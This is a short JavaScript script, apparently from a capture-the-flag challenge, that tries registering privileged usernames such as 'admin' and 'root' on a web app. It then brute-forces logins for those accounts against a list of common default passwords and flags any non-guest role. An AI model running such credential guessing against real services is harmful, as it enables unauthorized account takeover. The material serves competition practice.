import { login, register, me, req } from './cli.mjs';

const names = ['站主', '站长', 'administrator', 'root', 'superadmin', 'Admin', 'ADMIN', 'admin1', 'webmaster', 'owner', 'isctf', 'coinsheep'];
for (const n of names) {
  const r = await register(n, 'p');
  if (r.status === 200 && r.sid) {
    const m = await me(r.sid);
    console.log('REG+ME', n, '->', m.status, m.text);
  } else {
    console.log('REG', n, '->', r.status, r.text);
  }
}

console.log('\n=== login guessed privileged users with common passwords ===');
const pw = ['p', 'admin', 'admin123', 'password', '123456', '12345678', 'admin888', 'root', 'toor', 'qwerty', 'blog2026', 'Blog2026', 'isctf', 'ISCTF2026', 'isctf2026', 'coinsheep', '123456789', 'admin@123', 'Passw0rd!', 'letmein', 'iloveyou', '123123', 'abc123', '111111', '000000', '666666', '888888', 'admin123456', 'password123'];
const users = ['admin', '站主', '站长', 'administrator', 'root', 'coinsheep'];
for (const uu of users) {
  for (const pp of pw) {
    const r = await login(uu, pp);
    if (r.status === 200 && r.sid) {
      const m = await me(r.sid);
      const role = m.json && m.json.role;
      if (role !== 'guest') console.log('!!! HIT', uu, pp, m.text);
      else console.log('  ok-guest', uu, pp);
      break;
    }
  }
}
console.log('done');
